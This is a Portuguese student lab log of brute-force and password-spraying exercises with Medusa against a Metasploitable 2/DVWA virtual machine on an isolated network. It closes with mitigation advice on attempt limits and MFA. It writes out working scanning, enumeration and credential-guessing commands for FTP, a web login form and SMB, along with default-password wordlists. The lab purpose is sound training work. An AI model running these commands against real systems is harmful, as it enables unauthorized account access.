# Diário de Bordo — Desafio Medusa & Kali Linux

## 1. Ambiente do Laboratório

- **Máquina atacante:** Kali Linux
- **Máquina alvo:** Metasploitable 2 (`192.168.56.101`)
- **Rede utilizada:** Host-Only (VirtualBox)
- **Aplicação web acessada no navegador:** DVWA

Usar uma rede isolada (*host-only*) é como treinar artes marciais dentro de uma academia fechada com tatame, em vez de sair dando chutes no meio da rua. Lá dentro você pratica técnicas reais com segurança, sem machucar quem não tem nada a ver com isso e sem ninguém de fora se meter no treino.

---

## 2. Reconhecimento e Preparação das Wordlists

Primeiro, o mapeamento de portas no alvo para confirmar os serviços ativos (FTP, SSH, HTTP e SMB):

```bash
nmap -sV -p 21,22,80,445,139 192.168.56.101
```

Em seguida, a criação das *wordlists* simples de usuários e senhas:

```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```

**O que cada parte desses comandos faz:**
- `-e`: avisa para o terminal interpretar caracteres especiais dentro das aspas.
- `\n`: significa "quebra de linha" (como apertar Enter).
- `>`: em vez de mostrar na tela, redireciona o texto para dentro de um arquivo (`users.txt` e `pass.txt`), colocando um item por linha.

---

## 3. Cenário 1 — Força Bruta em FTP

Ataque simulado no serviço FTP com o Medusa e validação manual da conexão:

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
ftp 192.168.56.101
```

- **O que foi observado e validado:** Após rodar o comando acima, obtive os seguintes resultados:
- ![Teste FTP](imagens/comando-ftp-ip.png)
- E observei que houve apenas uma linha escrito a palavra FOUND, que eram as credenciais válidas para acesso.

---

## 4. Cenário 2 — Testes no Formulário Web (DVWA)

### Tentativa com módulo HTTP (`-M http`) — Falso Positivo

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
-m PAGE:'/dvwa/login.php' \
-m FORM:'username=^USER^&password=^PASS^&Login=Login' \
-m 'FAIL=Login failed' -t 6
```

**Pontos observados na prática:**
- Diferença entre `-p` (senha única) e `-P` (arquivo de lista).
- Avisos exibidos: `WARNING: Invalid method: PAGE / FORM / FAIL`.
- Resultado: todas as combinações retornaram `[SUCCESS]` (**falso positivo**).

No meu teste com `-M http`, o Medusa olhou para a página inicial do servidor e não viu nenhuma barreira do tipo "pop-up de senha do navegador". Por causa dessa regra simples demais, ele concluiu: *"Opa, consegui acessar!"* — e carimbou `[SUCCESS]` em todas as combinações (`user/qwerty`, `root/123456`...). Só que a ferramenta se enganou: ela nem chegou a testar o formulário de login do DVWA de verdade.

### Ajuste para módulo `web-form` (`-M web-form`)

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M web-form \
-m FORM:"/dvwa/login.php" \
-m DENY-SIGNAL:"Login failed" \
-m FORM-DATA:"post?username=&password=&Login=login"
```

- **O que foi observado:** o comando rodou sem erros de sintaxe, mas retornou `error code 302` (redirecionamento HTTP), pois o módulo `web-form` espera resposta `200 OK` para analisar a página.

---

## 5. Cenário 3 — Password Spraying em SMB

Enumeração dos usuários com `enum4linux`, criação das listas para *password spraying*, teste com Medusa (`-M smbnt`) e validação com `smbclient`:

```bash
enum4linux -a 192.168.56.101 | tee enum4_output.txt
less enum4_output.txt

echo -e "user\nmsfadmin\nservice" > smb_users.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt

medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
smbclient -L //192.168.56.101 -U msfadmin
```

- ![Teste SMB](images/smbnt--T-50.png)
- Assim como no teste FTP, obtive o retorno e observei que havia uma linha contendo Access Allowed. Isso acontece quando a medusa faz o teste de login além de criar as possíveis combinações. Sabendo disso, eu já poderia pegar essa informação que me foi retornada e aplicar de forma manual.

---

## 6. Recomendações de Mitigação e Reflexão

Nesse desafio, eu consegui testar, errar, compreender onde está o erro no comando e consertar. Além de ver, na prática, como funciona um ataque para descobrir senha de uma forma tão fácil que me deixou boquiaberto. Entendo que os usuários tendem a criar senhas fáceis para não esquecerem e ter que ficar redefinindo, mas estas mesmas senhas fáceis de lembrar acabam sendo um problema para o que elas deveriam proteger, seja de um banco, arquivos institucionais, organizacionais, e até mesmo pessoais.

Para dificultar este ataque malicioso, vejo a importância dos limitadores de tentativas e MFA (autenticação em dois fatores), sendo assim uma proteção mais eficaz contra essas situações.

Diante disso, considero este desafio como uma forma de conscientização para os meus próximos comportamentos na internet, e tenho plena certeza de que não terei os mesmos comportamentos de antes.
